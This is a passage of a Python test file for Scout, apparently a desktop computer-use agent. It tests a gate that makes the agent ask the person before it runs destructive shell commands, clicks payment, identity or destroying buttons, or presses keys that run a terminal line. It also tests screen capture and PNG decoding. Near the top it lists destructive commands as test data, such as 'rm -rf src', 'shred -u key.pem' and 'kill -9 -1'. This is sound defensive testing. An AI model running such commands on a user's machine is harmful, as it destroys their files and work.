    "rm-recursive": "rm -rf src", "find-delete": "find . -name '*.log' -delete",
    "git-discard": "git reset --hard HEAD~3", "truncate": "truncate -s 0 data.db", "shred": "shred -u key.pem",
    "mv-null": "mv notes.txt /dev/null", "crontab-remove": "crontab -r", "chmod-none": "chmod 000 thesis.tex",
    "kill-all": "kill -9 -1", "power": "shutdown -h now", "systemctl-power": "systemctl reboot",
}


def test_the_destructive_command_table_is_tested():
    assert set(DESTRUCTIVE_LINES) == {d.name for d in g.DESTRUCTIVE_COMMANDS}
    assert all(d.reason and d.commands for d in g.DESTRUCTIVE_COMMANDS)


@pytest.mark.parametrize("name", list(DESTRUCTIVE_LINES))
def test_destructive_commands_ask_the_person_on_a_persons_own_desktop_only(name):
    line = DESTRUCTIVE_LINES[name]
    assert g.destructive(line).name == name
    for mode in ("auto", "ask"):
        d = drive(f'type "{line}\\n"', term_fake(), mode=mode, yes=False)
        assert d.rules == ["destructive-command"] and d.asked and d.statuses == ["refused"], (name, mode)
        assert d.last.verdict.cls == "destructive-command"
    d = drive(f'type "{line}\\n"', term_fake(), mode="deny")
    assert d.statuses == ["refused"] and not d.asked
    d = drive(f'type "{line}\\n"', term_fake(disposable=True), mode="ask")
    assert d.statuses == ["done"] and not d.asked
    d = drive(f'type "{line}"', term_fake(), mode="ask")             # typed, not run: nothing to ask
    assert d.statuses == ["done"] and not d.asked


@pytest.mark.parametrize("line", ["rm notes.txt", "rm -f a.o b.o", "echo x > notes.txt", "rm -rf build dist",
                                  "rm -rf /tmp/scout-test", "find . -name '*.py'", "git clean -n", "git reset HEAD",
                                  "git push origin main", "kill -9 4242", "chmod 644 f", "mv a.txt b.txt",
                                  "crontab -l", "echo shutdown"])
def test_ordinary_commands_near_the_destructive_ones_do_not_ask(line):
    assert g.destructive(line) is None, line
    d = drive(f'type "{line}\\n"', term_fake(), mode="ask")
    assert d.statuses == ["done"] and not d.asked, line


@pytest.mark.parametrize("name", ["ODE solver", "Ode to Joy", "ode"])
def test_turkish_ode_alone_is_no_payment(name):
    """N11."""
    b = el(9, "push button", name, (10, 10, 120, 30))
    assert one(f"click {centre(b)}", b).outcome == g.ALLOWED
    assert approvals.payment_text("Hemen öde") and approvals.payment_text("Ödeme yap")


@pytest.mark.parametrize("title", ["Credit card statement 2026.odt", "Passport renewal.odt"])
def test_a_documents_or_terminals_title_is_no_form_field(title):
    """N12: typing in, and clicking beside, a document whose title holds a card or identity word."""
    doc = el(9, "document text", title, (0, 50, 1280, 700), focused=True)
    assert one('type "Rent is due on the first."', doc).outcome == g.ALLOWED
    assert one(f"click {centre(NEXT)}", NEXT, doc).outcome == g.ALLOWED
    term = el(9, "terminal", f"ada@box: ~/{title}", (0, 0, 1280, 800), focused=True)
    assert one(f"click {centre(NEXT)}", NEXT, term).outcome == g.ALLOWED
    assert one(f"click {centre(NEXT)}", NEXT, el(10, "entry", "Credit card", (0, 0, 9, 9))).rule == "payment-identity"


def test_a_cookie_dialog_as_large_as_the_window_is_still_the_context_of_its_ok():
    """N14: the size limit in `around` does not apply to a dialog, an alert or a banner."""
    dialog = el(20, "dialog", "We use cookies to track you", (0, 0, W, H))
    ok = el(21, "push button", "OK", (600, 700, 80, 30))
    v = one(f"click {centre(ok)}", dialog, ok)
    assert v.rule == "cookie"
    window = el(20, "frame", "We use cookies to track you", (0, 0, W, H))
    assert one(f"click {centre(ok)}", window, ok).outcome == g.ALLOWED           # a window title is no banner


@pytest.mark.parametrize("name", ["Move to Trash", "Move to bin", "Deactivate", "Close account", "Revoke access",
                                  "Purge", "Destroy"])
def test_more_destroying_wordings_ask(name):
    """N19."""
    b = el(9, "push button", name, (10, 10, 120, 30))
    assert one(f"click {centre(b)}", b).rule == "risky-target"


def test_remove_filter_is_harmless():
    b = el(9, "push button", "Remove filter", (10, 10, 120, 30))
    assert one(f"click {centre(b)}", b).outcome == g.ALLOWED
    assert one(f"click {centre(b)}", dataclasses.replace(b, name="Remove")).rule == "risky-target"


def test_a_search_with_address_bar_is_a_search_field():
    """N20."""
    bar = el(60, "entry", "Search with Google or enter address", (0, 0, 800, 30), focused=True)
    assert one("press enter", bar).outcome == g.ALLOWED
    assert one("press enter", dataclasses.replace(bar, name="Search with Google")).rule == "return-sends"


def test_in_a_terminal_ctrl_w_is_ordinary_and_ctrl_o_runs_the_line():
    """N20."""
    assert one("press ctrl+w", TERM).outcome == g.ALLOWED
    assert one("press ctrl+w", MESSAGE).rule == "key-combo"
    d = drive("press up\npress ctrl+o", term_fake(), mode="ask")
    assert d.rules == [g.ALLOWED, "unchecked-command"] and d.asked
    d = drive('type "sud"\nhold ctrl\ntype "o"', term_fake(), mode="ask")
    assert d.rules[-1] == "unchecked-command"
    assert one("press ctrl+o", MESSAGE).outcome == g.ALLOWED          # an editor's Open


def test_a_middle_button_released_on_a_terminal_pastes():
    """N20: the paste makes the line unknown, so the Return after it asks."""
    f = term_fake()
    d = drive(f"move {centre(TERM)}\nhold mouse middle\nrelease mouse middle\npress enter", f, mode="ask")
    assert d.rules[-1] == "unchecked-command" and d.asked


def test_a_terminals_typed_line_is_kept_by_the_app_not_the_element_id():
    """N20: a backend that gives the terminal another id on each read does not clear its typed line."""
    f = term_fake()
    f.then("post", lambda x: (x.drop(TERM.id), x.put(dataclasses.replace(TERM, id=18))))
    d = drive('type "rm -rf "\ntype "/\\n"', f)
    assert d.rules == [g.ALLOWED, "shell-danger"]


@pytest.mark.parametrize("field", ["カード番号", "卡号", "카드 번호", "رقم البطاقة", "Номер карты", "Kart numarası",
                                   "Numer karty"])
def test_card_fields_in_the_seven_languages_make_a_payment_page(field):
    """N21: "次へ" on a page with an entry "カード番号" goes to the person."""
    nxt = el(5, "push button", "次へ", (400, 400, 80, 30))
    card = el(7, "entry", field, (100, 300, 200, 30))
    assert one(f"click {centre(nxt)}", nxt, card).rule == "payment-identity", field


@pytest.mark.parametrize("field", ["パスポート番号", "身份证号", "주민등록번호", "رقم جواز السفر", "Номер паспорта",
                                   "TC Kimlik No", "PESEL"])
def test_identity_fields_in_the_seven_languages_make_an_identity_page(field):
    nxt = el(5, "push button", "Next", (400, 400, 80, 30))
    card = el(7, "entry", field, (100, 300, 200, 30))
    v = one(f"click {centre(nxt)}", nxt, card)
    assert v.rule == "payment-identity" and v.cls == "identity", field


# ================================================================================================ C5: capture
import random
import struct as _struct
import zlib as _zlib

from scout.computer import capture as cap
from scout.computer.backend import Frame


def picture(w: int = 320, h: int = 200, colour=(255, 255, 255), boxes=(), channels: int = 3) -> cap.Image:
    """An image of one colour with boxes ((x, y, w, h, colour), …) drawn on it."""
    px = bytes(colour[:channels])
    rows = [bytearray(px * w) for _ in range(h)]
    for x, y, bw, bh, col in boxes:
        for r in rows[y:y + bh]:
            r[x * channels:(x + bw) * channels] = bytes(col[:channels]) * bw
    return cap.Image(w, h, channels, tuple(bytes(r) for r in rows))


def frame_of(img: cap.Image, region=None, scale: float = 1.0) -> Frame:
    return Frame(cap.encode(img), img.width, img.height, region, scale)


class Clock:
    """A clock that moves only when Scout sleeps."""

    def __init__(self):
        self.t = 0.0
        self.slept: list[float] = []

    def __call__(self) -> float:
        return self.t

    def sleep(self, s: float) -> None:
        self.slept.append(s)
        self.t += s


def capturer(fake: FakeBackend, **settings) -> tuple[cap.Capturer, Clock]:
    clock = Clock()
    return cap.Capturer(fake, cap.CaptureSettings(**settings), clock=clock, sleep=clock.sleep), clock


def reference_png(img: cap.Image, filters: list[int], colour: int | None = None, palette: bytes | None = None,
                  stored: list[bytes] | None = None) -> bytes:
    """A PNG written the slow, obvious way, row by row with the given filter types (the test's own encoder)."""
    bpp = 1 if palette else img.channels
    rows = stored or list(img.rows)
    out = bytearray()
    prior = bytes(len(rows[0]))
    for row, ft in zip(rows, filters):
        f = bytearray(len(row))
        for i, v in enumerate(row):
            a = row[i - bpp] if i >= bpp else 0
            b = prior[i]
            c_ = prior[i - bpp] if i >= bpp else 0
            pred = [0, a, b, (a + b) // 2, None][ft]
            if ft == 4:
                p = a + b - c_
                pa, pb, pc = abs(p - a), abs(p - b), abs(p - c_)
                pred = a if pa <= pb and pa <= pc else b if pb <= pc else c_
            f[i] = (v - pred) & 0xFF
        out += bytes([ft]) + f
        prior = row
    ctype = colour if colour is not None else {1: 0, 2: 4, 3: 2, 4: 6}[img.channels]

    def chunk(kind, data):
        return _struct.pack(">I", len(data)) + kind + data + _struct.pack(">I", _zlib.crc32(kind + data) & 0xFFFFFFFF)
    body = chunk(b"IHDR", _struct.pack(">IIBBBBB", img.width, len(rows), 8, ctype, 0, 0, 0))
    if palette:
        body += chunk(b"PLTE", palette)
    return cap.PNG_SIGNATURE + body + chunk(b"IDAT", _zlib.compress(bytes(out))) + chunk(b"IEND", b"")


def noisy(w: int, h: int, channels: int, seed: int) -> cap.Image:
    rnd = random.Random(seed)
    return cap.Image(w, h, channels, tuple(bytes(rnd.randrange(256) for _ in range(w * channels)) for _ in range(h)))


# -- the codec
@pytest.mark.parametrize("channels", [1, 2, 3, 4])
def test_every_png_filter_type_decodes_exactly(channels):
    img = noisy(37, 25, channels, seed=channels)
    filters = [i % 5 for i in range(img.height)]
    assert cap.decode(reference_png(img, filters)).image.rows == img.rows
    assert cap.decode(cap.encode(img)).image.rows == img.rows               # Scout's own encoder round-trips


def test_a_palette_png_decodes_to_rgb():
    palette = bytes([10, 20, 30, 200, 100, 0, 255, 255, 255])
    stored = [bytes([0, 1, 2, 1]), bytes([2, 2, 0, 0])]
    img = cap.Image(4, 2, 1, tuple(stored))
    d = cap.decode(reference_png(img, [1, 4], colour=3, palette=palette, stored=stored))
    assert d.image.channels == 3
    assert d.image.rows[0] == bytes([10, 20, 30, 200, 100, 0, 255, 255, 255, 200, 100, 0])


def test_decoding_against_the_frame_before_gives_the_same_pixels():
    rnd = random.Random(7)
    base = noisy(64, 48, 3, seed=1)
    before = cap.decode(reference_png(base, [rnd.randrange(5) for _ in range(48)]))
    for trial in range(20):
        rows = [bytearray(r) for r in base.rows]
        for _ in range(rnd.randrange(1, 4)):
            y, x = rnd.randrange(48), rnd.randrange(64)
            rows[y][x * 3:x * 3 + 3] = bytes(rnd.randrange(256) for _ in range(3))
        img = cap.Image(64, 48, 3, tuple(bytes(r) for r in rows))
        png = reference_png(img, [rnd.randrange(5) for _ in range(48)])
        assert cap.decode(png, before).image.rows == cap.decode(png).image.rows == img.rows, trial


@pytest.mark.parametrize("bad,what", [
    (b"GIF89a", "not a PNG"), (cap.PNG_SIGNATURE + b"\x00\x00", "cut short"),
])
def test_a_frame_scout_cannot_read_names_the_fix(bad, what):
    with pytest.raises(cap.CaptureError, match=what) as e:
        cap.decode(bad)
    assert "Fix:" in str(e.value)


def _png(ihdr: bytes, idat: bytes, *, palette: bytes | None = None) -> bytes:
    def chunk(kind, data):
        return _struct.pack(">I", len(data)) + kind + data + _struct.pack(">I", _zlib.crc32(kind + data) & 0xFFFFFFFF)
    return (cap.PNG_SIGNATURE + chunk(b"IHDR", ihdr) + (chunk(b"PLTE", palette) if palette else b"")
            + chunk(b"IDAT", idat) + chunk(b"IEND", b""))


def _unfinished(data: bytes) -> bytes:
    """A zlib stream with every row in it but no end (no final block, no checksum)."""
    z = _zlib.compressobj()
    return z.compress(data) + z.flush(_zlib.Z_SYNC_FLUSH)


def _ihdr(w: int, h: int, colour: int = 2, interlace: int = 0, depth: int = 8) -> bytes:
    return _struct.pack(">IIBBBBB", w, h, depth, colour, 0, 0, interlace)


def test_a_sixteen_bit_or_interlaced_png_is_refused_with_the_fix():
    png = bytearray(cap.encode(picture(4, 4)))
    png[24] = 16                                                             # bit depth
    with pytest.raises(cap.CaptureError, match="bit depth 16.*Fix: the backend must send 8-bit RGB"):
        cap.decode(bytes(png))
    interlaced = _png(_ihdr(4, 4, interlace=1), _zlib.compress(b"\x00" + b"\xff" * 12) * 1)
    with pytest.raises(cap.CaptureError, match="interlaced.*Fix: .*not interlaced"):
        cap.decode(interlaced)


@pytest.mark.parametrize("name,png,what", [
    ("a short header", _png(_ihdr(4, 4)[:10], _zlib.compress(b"\x00" * 52)), "header is malformed"),
    ("zero width", _png(_ihdr(0, 4), _zlib.compress(b"\x00" * 4)), "1 to 16384 a side"),
    ("too high", _png(_ihdr(4, 20000), _zlib.compress(b"\x00")), "1 to 16384 a side"),
    ("too many bytes", _png(_ihdr(16000, 16000, colour=6), _zlib.compress(b"\x00")), "more than Scout reads"),
    ("a decompression bomb", _png(_ihdr(1, 1), _zlib.compress(b"\x00" * (20 * 1024 * 1024), 9)),
     "more data than its header says"),
    ("too few rows", _png(_ihdr(4, 4), _zlib.compress(b"\x00" * 13)), "fewer rows"),
    ("damaged data", _png(_ihdr(4, 4), b"not zlib at all"), "damaged"),
    ("truncated", cap.encode(picture(40, 40))[:60], "cut short"),
    ("a bad filter type", _png(_ihdr(1, 1), _zlib.compress(b"\x09\x00\x00\x00")), "filter type 9"),
    ("no header", cap.PNG_SIGNATURE + b"\x00\x00\x00\x00IEND\xaeB`\x82", "no header"),
    ("a cut IEND", cap.encode(picture(4, 4))[:-4], "cut short"),                                        # N24
    ("an unfinished zlib stream", _png(_ihdr(4, 4), _unfinished(b"\x00" * 52)), "stream ends"),
])
def test_every_malformed_png_is_a_capture_error_with_the_fix(name, png, what):
    with pytest.raises(cap.CaptureError, match=what) as e:
        cap.decode(png)
    assert "Fix:" in str(e.value), name


def test_a_frame_of_another_colour_type_with_the_same_stride_is_decoded_on_its_own():
    """RGB 4 wide then RGBA 3 wide (both 12 bytes a row), the same filtered bytes with the Sub filter: the rows
    differ (Sub works per pixel), so decoding against the frame before must not reuse its rows."""
    raw = b"".join(b"\x01" + bytes(range(y, y + 12)) for y in range(3))
    rgb = cap.decode(_png(_ihdr(4, 3, colour=2), _zlib.compress(raw)))
    png = _png(_ihdr(3, 3, colour=6), _zlib.compress(raw))
    assert cap.decode(png, rgb).image == cap.decode(png).image
    assert cap.decode(png, rgb).image.rows != rgb.image.rows


# -- unchanged frames are skipped
def test_an_unchanged_frame_is_not_sent_again():
    fake = FakeBackend()
    fake.frame = frame_of(picture())
    c5, _ = capturer(fake)
    first = c5.frame()
    again = c5.frame()
    assert first.changed and not again.changed
    assert again.png == first.png and again.source is first.source
    assert [s.changed for s in c5.ring.latest(5)] == [True, False]


def test_the_same_pixels_in_other_png_bytes_are_unchanged():
    fake = FakeBackend()
    img = picture(boxes=[(10, 10, 30, 30, (0, 0, 0))])
    fake.frame = frame_of(img)
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = Frame(reference_png(img, [4] * img.height), img.width, img.height)    # other filters, same pixels
    assert not c5.frame().changed


def test_a_small_change_counts_even_where_freefalls_mean_would_miss_it():
    fake = FakeBackend()
    fake.frame = frame_of(picture(1280, 800))
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = frame_of(picture(1280, 800, boxes=[(600, 400, 12, 12, (0, 160, 0))]))     # a ticked box
    shot = c5.frame()
    assert shot.changed and shot.score < 1.5                                 # Freefall's mean: under its 1.5


def test_a_hue_change_at_the_same_brightness_counts():
    fake = FakeBackend()
    fake.frame = frame_of(picture(boxes=[(0, 0, 40, 40, (200, 0, 0))]))
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = frame_of(picture(boxes=[(0, 0, 40, 40, (0, 200, 0))]))
    assert c5.frame().changed


def test_a_change_of_a_few_faint_pixels_does_not_count():
    fake = FakeBackend()
    fake.frame = frame_of(picture(1280, 800, colour=(250, 250, 250)))
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = frame_of(picture(1280, 800, colour=(250, 250, 250), boxes=[(5, 5, 1, 1, (249, 249, 249))]))
    assert not c5.frame().changed


def test_force_sends_an_unchanged_frame():
    fake = FakeBackend()
    fake.frame = frame_of(picture())
    c5, _ = capturer(fake)
    c5.frame()
    assert c5.frame(force=True).changed


# -- a changed frame is sent once it settled
def test_a_changed_frame_is_sent_after_it_settles():
    fake = FakeBackend()
    a, b, final = (frame_of(picture(boxes=[(i * 20, 0, 20, 20, (0, 0, 0))])) for i in range(3))
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=3000)
    fake.frame = a
    c5.frame()
    fake.show(b, b, final)                     # an animation: b, then the final screen, which stays
    shot = c5.frame()
    assert shot.changed and shot.settled
    assert shot.png == final.png
    # the first frame settled at 0.3 s; then b, b, and the final screen at 0.5 s, unchanged until 0.8 s: it waited
    # for the final screen to stay unchanged for 300 ms, polling every 100 ms
    assert clock.t == pytest.approx(0.8) and all(s == pytest.approx(0.1) for s in clock.slept)


def test_a_screen_that_never_settles_gives_the_newest_frame_marked_unsettled():
    fake = FakeBackend()
    frames = [frame_of(picture(boxes=[((i % 10) * 20, 0, 20, 20, (0, 0, 0))])) for i in range(60)]
    fake.show(*frames)
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=1000)
    shot = c5.frame()
    assert shot.changed and not shot.settled
    assert clock.t == pytest.approx(1.0)
    assert shot.png == frames[10].png          # the newest frame when the time ran out


def test_a_clock_that_does_not_move_never_stalls_the_wait():
    fake = FakeBackend()
    c5 = cap.Capturer(fake, cap.CaptureSettings(poll_ms=100, settle_ms=1000), clock=lambda: 0.0,
                      sleep=lambda s: None)
    shot = c5.frame()
    assert not shot.settled and fake.calls.count("capture") == 12


def test_quiet_ms_zero_takes_one_capture():
    fake = FakeBackend()
    c5, clock = capturer(fake, quiet_ms=0)
    assert c5.frame().settled and clock.slept == [] and fake.calls == ["capture"]


# -- the ring
def test_the_ring_keeps_the_last_frames_in_memory_only(monkeypatch, tmp_path):
    import builtins
    import pathlib

    def no_files(*a, **k):
        raise AssertionError("capture must never write a file")
    real_open = builtins.open

    def guarded_open(file, mode="r", *a, **k):
        if any(m in mode for m in "wax+"):
            no_files()
        return real_open(file, mode, *a, **k)
    monkeypatch.setattr(builtins, "open", guarded_open)
    monkeypatch.setattr(pathlib.Path, "write_bytes", no_files)
    monkeypatch.setattr(pathlib.Path, "write_text", no_files)
    fake = FakeBackend(320, 200)
    c5, _ = capturer(fake, ring=3, max_width=None)
    for i in range(5):
        fake.frame = frame_of(picture(boxes=[(i * 10, 0, 10, 10, (0, 0, 0))]))
        c5.frame()
        c5.inspect(c.Rect(0, 0, 100, 100, "grid"))
    assert len(c5.ring) == 3 and c5.ring.seq == 5 and c5.ring.changes == 5
    assert [s.seq for s in c5.ring.latest(3)] == [3, 4, 5]


# -- the setting
def test_by_default_the_frame_is_the_backends_own_png_at_full_resolution():
    fake = FakeBackend()
    fake.frame = frame_of(picture(1280, 800, boxes=[(1, 1, 3, 3, (9, 9, 9))]))
    shot, _ = capturer(fake)
    s = shot.frame()
    assert s.png is fake.frame.png and (s.width, s.height) == (1280, 800) and not s.scaled
    assert cap.CaptureSettings.from_env({}).max_width is None
    assert cap.CaptureSettings.from_env({"SCOUT_COMPUTER_FRAME": "full"}).max_width is None


def test_the_frame_setting_is_honoured(monkeypatch):
    settings = cap.CaptureSettings.from_env({"SCOUT_COMPUTER_FRAME": "640"})
    assert settings.max_width == 640
    fake = FakeBackend()
    fake.frame = frame_of(picture(1280, 800, boxes=[(0, 0, 100, 100, (200, 10, 30)),
                                                    (1180, 700, 100, 100, (0, 90, 200))]))
    clock = Clock()
    c5 = cap.Capturer(fake, settings, clock=clock, sleep=clock.sleep)
    shot = c5.frame()
    assert (shot.width, shot.height) == (640, 400) and shot.scaled
    img = cap.decode(shot.png).image
    # scaled, not cropped: a box at the far corner of the screen is at the far corner of the frame, half its size
    assert (img.width, img.height) == (640, 400) and img.rows[10][30:33] == bytes([200, 10, 30])
    assert img.rows[390][630 * 3:631 * 3] == bytes([0, 90, 200]) and img.rows[340][580 * 3:581 * 3] != bytes(
        [0, 90, 200])
    # the element table stays in the backend's own pixels; its listing shows the rectangles on the frame
    button = Element(1, "push button", "OK", rect=(100, 200, 80, 40))
    [(same, rect)] = shot.listing([button])
    assert same is button and rect == (50, 100, 40, 20)
    # the setting is read by a Capturer made without settings
    fake.frame = frame_of(picture(1280, 800, boxes=[(0, 0, 100, 100, (200, 10, 30))]))
    monkeypatch.setenv("SCOUT_COMPUTER_FRAME", "640")
    assert cap.Capturer(fake).settings.max_width == 640
    # a frame already narrower than the setting is sent as it is
    clock = Clock()
    narrow = cap.Capturer(FakeBackend(320, 200), settings, clock=clock, sleep=clock.sleep).frame()
    assert (narrow.width, narrow.height) == (320, 200) and not narrow.scaled


@pytest.mark.parametrize("value", ["abc", "100", "0", "-640", "640px", "99999", "6 40", "١٢٨٠"])
def test_a_bad_frame_setting_is_refused_with_the_fix(value):
    with pytest.raises(cap.CaptureError) as e:
        cap.CaptureSettings.from_env({"SCOUT_COMPUTER_FRAME": value})
    msg = str(e.value)
    assert "SCOUT_COMPUTER_FRAME" in msg and repr(value) in msg and "Fix:" in msg and "full" in msg


@pytest.mark.parametrize("field,value", [("max_width", 10), ("max_width", 99999), ("threshold", 0.0),
                                         ("threshold", float("nan")), ("poll_ms", 0), ("quiet_ms", -1),
                                         ("settle_ms", 10 ** 9), ("ring", 1), ("ring", True), ("inspect_zoom", 0),
                                         ("inspect_edge", 1.5)])
def test_capture_settings_are_held_to_their_bounds(field, value):
    with pytest.raises(ValueError, match=f"CaptureSettings.{field}"):
        cap.CaptureSettings(**{field: value})


def test_every_capture_setting_is_one_table_entry():
    fields = {f.name for f in dataclasses.fields(cap.CaptureSettings)}
    assert [s.field for s in cap.SETTINGS] == [f.name for f in dataclasses.fields(cap.CaptureSettings)]
    assert fields == {s.field for s in cap.SETTINGS}
    defaults = cap.CaptureSettings()
    for s in cap.SETTINGS:
        assert s.doc and getattr(defaults, s.field) == s.default
    assert [s.env for s in cap.SETTINGS if s.env] == ["SCOUT_COMPUTER_FRAME"]


# -- inspect
def test_inspect_crops_at_full_resolution_and_zooms_a_small_region():
    fake = FakeBackend()
    img = picture(1280, 800, boxes=[(100, 100, 10, 10, (200, 10, 30))])
    fake.frame = frame_of(img)
    c5, _ = capturer(fake, max_width=640)                   # the model sees a half-size frame
    c5.frame()
    crop = c5.inspect(c.Rect(50, 50, 10, 10, "pixels"))     # frame pixels 50..60 = full-resolution 100..120
    assert crop.frame_rect == (50, 50, 10, 10) and crop.source_rect == (100, 100, 20, 20)
    assert crop.zoom == 4 and (crop.width, crop.height) == (80, 80)
    pixels = cap.decode(crop.png).image
    assert pixels.rows[0][:3] == bytes([200, 10, 30]) and pixels.rows[79][-3:] == bytes([255, 255, 255])
    assert pixels.rows[39][39 * 3:40 * 3] == bytes([200, 10, 30])     # full-resolution pixel (109, 109), zoomed


def test_inspect_in_the_grid_convention():
    fake = FakeBackend(1000, 500)
    c5, _ = capturer(fake, inspect_zoom=1)
    c5.frame()
    crop = c5.inspect(c.Rect(100, 200, 300, 400, "grid"))
    assert crop.source_rect == (100, 100, 300, 200)


@pytest.mark.parametrize("rect,want", [
    (c.Rect(1200, 700, 500, 500, "pixels"), (1200, 700, 80, 100)),    # past the right and bottom edges: clipped
    (c.Rect(900, 900, 500, 500, "grid"), (1152, 720, 128, 80)),
    (c.Rect(0, 0, 5000, 5000, "pixels"), (0, 0, 1280, 800)),
])
def test_inspect_bounds_are_clipped_to_the_frame(rect, want):
    fake = FakeBackend()
    c5, _ = capturer(fake)
    c5.frame()
    assert c5.inspect(rect).source_rect == want


@pytest.mark.parametrize("rect", [
    c.Rect(1280, 0, 10, 10, "pixels"), c.Rect(-5, 0, 10, 10, "pixels"), c.Rect(10, 10, 0, 10, "pixels"),
    c.Rect(10, 10, 10, -3, "pixels"), c.Rect(1001, 0, 10, 10, "grid"),
])
def test_an_empty_or_outside_inspect_region_is_refused(rect):
    fake = FakeBackend()
    c5, _ = capturer(fake)
    c5.frame()
    with pytest.raises(cap.Refused):
        c5.inspect(rect)


def test_inspect_before_any_frame_is_refused():
    c5, _ = capturer(FakeBackend())
    with pytest.raises(cap.Refused, match="needs a frame first"):
        c5.inspect(c.Rect(0, 0, 10, 10, "pixels"))


def test_inspect_from_a_parsed_command():
    fake = FakeBackend()
    c5, _ = capturer(fake)
    shot = c5.frame()
    t = c.parse("inspect 10 20 30 40", coords="pixels", size=(shot.width, shot.height))
    assert t.ok
    assert c5.inspect(t.commands[0].rect).source_rect == (10, 20, 30, 40)


# -- the mapping round trip
@pytest.mark.parametrize("region,scale,max_width", [
    (None, 1.0, None), ((0.0, 0.0, 640.0, 400.0), 2.0, None), ((-1280.0, 200.0, 1280.0, 800.0), 1.0, 640),
    (None, 1.0, 500),
])
def test_the_mapping_round_trips_between_screenshot_and_screen(region, scale, max_width):
    fake = FakeBackend()
    fake.frame = frame_of(picture(1280, 800), region, scale)
    c5, _ = capturer(fake, max_width=max_width)
    shot = c5.frame()
    m = shot.mapping
    for px, py in [(0, 0), (shot.width - 1, shot.height - 1), (shot.width // 3, shot.height // 7)]:
        sx, sy = m.to_screen(px, py)
        assert m.to_shot(sx, sy) == (px, py)
        assert m.from_device(*m.to_device(sx, sy)) == pytest.approx((sx, sy))
    # the crop's own mapping lands on the same place of the screen as the frame's
    crop = c5.inspect(c.Rect(shot.width // 4, shot.height // 4, 40, 30, "pixels"))
    for cx, cy in [(0, 0), (crop.width - 1, crop.height - 1)]:
        sx, sy = crop.mapping.to_screen(cx, cy)
        assert crop.mapping.to_shot(sx, sy) == (cx, cy)
        fx, fy = m.to_shot(sx, sy)
        x, y, w, h = crop.frame_rect
        # at a scale that is not a whole number, the crop covers the edge pixels of the frame rectangle whole: its
        # last pixel may fall one frame pixel past the edge, never more
        assert x <= fx <= x + w and y <= fy <= y + h


# -- varied setups: a backend that cannot capture
@pytest.mark.parametrize("how,code_fix", [
    ("fail", "check the desktop helper"), ("time_out", "did not answer in time"),
])
def test_a_backend_that_cannot_capture_names_the_cause_and_the_fix(how, code_fix):
    fake = FakeBackend()
    getattr(fake, how)("capture")
    c5, _ = capturer(fake)
    with pytest.raises(cap.CaptureError) as e:
        c5.frame()
    assert "fake could not capture the screen" in str(e.value) and code_fix in str(e.value)


def test_a_frame_whose_size_disagrees_with_its_png_is_refused():
    fake = FakeBackend()
    fake.frame = Frame(cap.encode(picture(320, 200)), 640, 400)
    c5, _ = capturer(fake)
    with pytest.raises(cap.CaptureError, match="Fix: the backend's Frame must give the PNG's own size"):
        c5.frame()


def test_every_seam_error_code_has_a_fix():
    from scout.computer.backend import CODES
    assert {"failed", "timeout", "unsupported", "refused", "gone"} <= set(cap.FIXES)
    assert set(cap.FIXES) <= set(CODES)


def test_the_frame_sent_stays_known_when_the_ring_fills_with_unchanged_ones():
    fake = FakeBackend(320, 200)
    c5, _ = capturer(fake, ring=2)
    first = c5.frame()
    for _ in range(5):
        assert not c5.frame().changed
    assert c5.sent is not None and c5.sent.seq == first.seq
    assert c5.inspect(c.Rect(0, 0, 10, 10, "pixels")).source_rect == (0, 0, 10, 10)


def test_the_same_pixels_on_another_part_of_the_screen_are_a_change():
    fake = FakeBackend()
    img = picture()
    fake.frame = frame_of(img)
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = frame_of(img, region=(320.0, 0.0, 320.0, 200.0))
    shot = c5.frame()
    assert shot.changed and shot.mapping.region == (320.0, 0.0, 320.0, 200.0)


# -- the change test at any resolution, a blinking caret, a slow fade
def test_a_small_dot_on_a_4k_screen_counts():
    fake = FakeBackend(3840, 2160)
    fake.frame = frame_of(picture(3840, 2160, colour=(255,), channels=1))
    c5, _ = capturer(fake)
    c5.frame()
    fake.frame = frame_of(picture(3840, 2160, colour=(255,), boxes=[(2000, 1000, 3, 3, (0,))], channels=1))
    assert c5.frame().changed
    assert cap.Image(3840, 2160, 1, ()).grid() == (192, 108)              # cells of at most 20 pixels


def test_a_blinking_caret_does_not_stop_the_settling_but_a_typed_bar_is_a_change_against_the_frame_sent():
    """N17: the caret rule applies while settling only; `frame()` reports every change against the frame sent (a
    typed "I" or "|" is 2x16 pixels)."""
    blank = frame_of(picture(1280, 800))
    caret = frame_of(picture(1280, 800, boxes=[(300, 200, 2, 18, (0, 0, 0))]))
    fake = FakeBackend()
    fake.frame = blank
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=3000)
    c5.frame()
    fake.show(caret, blank, caret, blank, caret)                # the caret blinks while settling
    shot = c5.frame()
    assert shot.settled and clock.t == pytest.approx(0.6)       # 0.3 for the first frame, 0.3 quiet: never restarted
    fake.show(caret)                                            # a typed "I", there to stay
    assert c5.frame().changed


def test_a_blinking_block_cursor_does_not_stop_the_settling():
    """N17: the same small area going back and forth between two pictures (an 8x16 block)."""
    off = frame_of(picture(1280, 800))
    on = frame_of(picture(1280, 800, boxes=[(300, 200, 8, 16, (0, 0, 0))]))
    fake = FakeBackend()
    fake.frame = off
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=3000)
    c5.frame()
    fake.show(*([on, off] * 20))
    shot = c5.frame()
    assert shot.settled and clock.t < 1.5
    # a box that moves on (not back) keeps it from settling
    moving = [frame_of(picture(1280, 800, boxes=[(300 + 10 * i, 200, 8, 16, (0, 0, 0))])) for i in range(40)]
    fake = FakeBackend()
    fake.show(*moving)
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=1000)
    assert not c5.frame().settled


def test_a_slow_fade_does_not_settle_half_way():
    """Each step of the fade is below the threshold, but the frame is compared with the one that began the quiet
    period: the screen settles only once the fade has ended."""
    steps = [frame_of(picture(320, 200, colour=(200 - i, 200 - i, 200 - i))) for i in range(12)]
    fake = FakeBackend(320, 200)
    fake.frame = steps[0]
    fake.show(*steps)
    c5, _ = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=5000, threshold=2.0)
    shot = c5.frame()
    assert shot.settled and shot.png == steps[-1].png


def test_the_ring_keeps_no_decoded_pixels():
